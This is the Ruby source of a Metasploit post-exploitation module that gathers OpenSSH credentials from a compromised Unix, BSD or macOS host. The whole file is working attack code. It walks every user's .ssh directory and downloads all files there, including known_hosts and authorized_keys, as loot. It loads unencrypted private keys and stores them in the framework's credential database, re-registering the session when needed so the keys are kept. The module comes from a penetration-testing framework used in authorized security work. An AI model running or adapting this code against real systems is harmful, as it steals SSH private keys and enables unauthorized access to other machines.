##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

require 'sshkey'

class MetasploitModule < Msf::Post
  include Msf::Post::File
  include Msf::Post::Unix

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'Multi Gather OpenSSH PKI Credentials Collection',
        'Description' => %q{
          This module will collect the contents of all users' .ssh directories on the targeted
          machine. Additionally, known_hosts and authorized_keys and any other files are also
          downloaded. This module is largely based on firefox_creds.rb.
        },
        'License' => MSF_LICENSE,
        'Author' => ['Jim Halfpenny'],
        'Platform' => %w[bsd linux osx unix],
        'SessionTypes' => ['meterpreter', 'shell' ],
        'Compat' => {
          'Meterpreter' => {
            'Commands' => %w[
              stdapi_fs_ls
              stdapi_fs_separator
            ]
          }
        },
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'SideEffects' => [],
          'Reliability' => []
        }
      )
    )
  end

  def run
    print_status('Finding .ssh directories')
    paths = enum_user_directories.map { |d| d + '/.ssh' }
    # Array#select! is only in 1.9
    paths = paths.select { |d| directory?(d) }

    if paths.nil? || paths.empty?
      print_error('No users found with a .ssh directory')
      return
    end

    print_status("Looting #{paths.count} .ssh directories")
    download_loot(paths)
  end

  def download_loot(paths)
    paths.each do |path|
      path.chomp!

      print_status("Looting #{path} directory")

      unless executable?(path)
        print_warning("Cannot access directory: #{path} . Missing execute permission. Skipping.")
        next
      end

      if session.type == 'meterpreter'
        sep = session.fs.file.separator
        files = session.fs.dir.entries(path)
      else
        # Guess, but it's probably right
        sep = '/'
        files = cmd_exec("ls -1 #{path}").split(/\r\n|\r|\n/)
      end
      path_array = path.split(sep)
      path_array.pop
      user = path_array.pop
      files.each do |file|
        next if ['.', '..'].include?(file)

        file_path = "#{path}#{sep}#{file}"

        unless readable?(file_path)
          print_warning("Cannot read file: #{file_path} . Missing read permission. Skipping.")
          next
        end

        data = read_file("#{path}#{sep}#{file}")
        file = file.split(sep).last

        loot_path = store_loot("ssh.#{file}", 'text/plain', session, data, "ssh_#{file}", "OpenSSH #{file} File")
        print_good("Downloaded #{path}#{sep}#{file} -> #{loot_path}")

        # store only ssh private keys
        next if SSHKey.valid_ssh_public_key? data

        begin
          key = SSHKey.new(data, passphrase: '')

          credential_data = {
            origin_type: :session,
            session_id: session_db_id,
            post_reference_name: refname,
            private_type: :ssh_key,
            private_data: key.key_object.to_s,
            username: user,
            workspace_id: myworkspace_id
          }

          save_credential(credential_data)
        rescue OpenSSL::OpenSSLError => e
          print_error("Could not load SSH Key: #{e.message}")
        end
      end
    end
  end

  def save_credential(credential_data)
    create_credential(credential_data)
  rescue ActiveRecord::RecordInvalid => e
    unless recover_session_origin
      print_warning("Could not save credential to database: #{e.message}")
      return
    end

    credential_data[:session_id] = session_db_id
    credential_data[:workspace_id] = myworkspace_id
    begin
      create_credential(credential_data)
    rescue ActiveRecord::RecordInvalid => retry_error
      print_warning("Could not save credential to database: #{retry_error.message}")
    end
  end

  def recover_session_origin
    return true unless session_db_id.nil?
    return false unless framework.db&.active

    workspace = framework.db.workspace
    with_session_db_lock do
      next unless session_db_id.nil?

      session.workspace = workspace.name
      framework.db.report_session(session: session, workspace: workspace)
    end
    !session_db_id.nil?
  rescue ActiveRecord::RecordInvalid, ActiveRecord::StatementInvalid => e
    print_warning("Could not re-register session in database: #{e.message}")
    false
  end

  # Run a block while holding the session database lock.
  #
  # @yield Runs the given block while holding the session database lock.
  # @return [Object] The value returned by the block.
  #
  def with_session_db_lock(&)
    if framework.sessions.respond_to?(:synchronize_db_records)
      framework.sessions.synchronize_db_records(&)
    else
      yield
    end
  end
end
